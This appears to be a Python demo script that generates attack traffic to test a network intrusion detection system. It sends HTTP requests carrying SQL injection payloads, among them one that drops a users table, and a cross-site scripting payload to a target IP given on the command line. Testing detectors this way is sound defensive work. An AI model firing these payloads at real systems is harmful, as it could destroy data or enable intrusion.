import socket
import sys
import time
import random

def simulate_webattack(target_ip):
    print(f"\n" + "="*50)
    print(f"🚀 NIDS DEMO: WEB EXPLOIT ATTACK")
    print(f"🎯 TARGET : {target_ip}:80")
    print("="*50)
    
    payloads = [
        "GET /login.php?user=' OR 1=1 -- HTTP/1.1\r\nHost: target.com\r\n\r\n", 
        "GET /admin.php?id=1;DROP TABLE users-- HTTP/1.1\r\nHost: target.com\r\n\r\n",
        "GET /search?q=<script>alert('ALARM')</script> HTTP/1.1\r\nHost: target.com\r\n\r\n"
    ]
    
    # Send 10 packets. Total volume < 100 triggers 'Web Attack' label.
    for i in range(10):
        try:
            payload = random.choice(payloads)
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect((target_ip, 80))
            s.send(payload.encode('utf-8'))
            s.close()
            print(f"[*] Malicious payload {i+1}/10 sent...")
            time.sleep(0.02)
        except:
            break
    print(f"\n✅ Web Exploit Sequence Complete. Check NIDS Dashboard.")

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python web_attack.py [NIDS_IP]")
        sys.exit()
    simulate_webattack(sys.argv[1])